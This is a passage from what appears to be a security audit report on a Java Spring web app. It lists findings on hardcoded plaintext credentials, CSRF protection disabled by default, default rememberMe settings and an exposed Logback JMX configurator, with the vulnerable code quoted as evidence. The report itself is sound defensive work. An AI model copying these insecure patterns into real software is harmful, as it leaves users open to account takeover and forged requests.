- **Evidence**:
```
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded in source code. Anyone with access to the repository/jar can log in as `admin` (ADMIN role). Passwords are also stored without any `PasswordEncoder`, meaning they are plaintext. Credentials should be externalized and hashed with BCrypt.

### [HIGH] CSRF protection disabled by default / configurable off
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:53`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The custom `csrfRequestMatcher` returns `false` (no CSRF check) whenever `csrfEnabled` is false, which is the default. All state-changing requests (POST, etc.) are then unprotected, allowing an attacker to forge authenticated requests (e.g., via `rememberMe` cookies, which keep sessions valid long-term) from a victim's browser. Additionally, the matcher only checks the HTTP method, so any configured exclusion is redundant and the design invites misconfiguration.

### [MEDIUM] Long-lived sessions via rememberMe without token protection configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:86`
- **CWE**: CWE-613
- **Evidence**:
```
.rememberMe();
```
- **Explanation**: `rememberMe()` is enabled with default settings: the remember-me cookie is a hash-based token with no configured key or token repository. The default key is a random value generated at startup, but the cookie persists across sessions and, combined with the disabled CSRF above, gives an attacker a long window to ride a victim's session. No `rememberMeServices` key or cookie customization is provided, and stolen remember-me cookies cannot be revoked.

## src/main/resources/logback-online.xml

### [LOW] JMX Configurator enabled exposing log management MBean
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-486
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers a Logback JMX MBean that allows runtime modification of logger levels and reloading of the logging configuration. If the JVM is run with a JMX remote connector enabled (or in an environment where JMX is exposed, e.g., misconfigured container/monitoring setup), an attacker with JMX access can alter logging (suppressing audit/error logs to hide activity) or trigger configuration reload pointing at attacker-influenced resources. Impact is limited without JMX access, hence LOW severity.
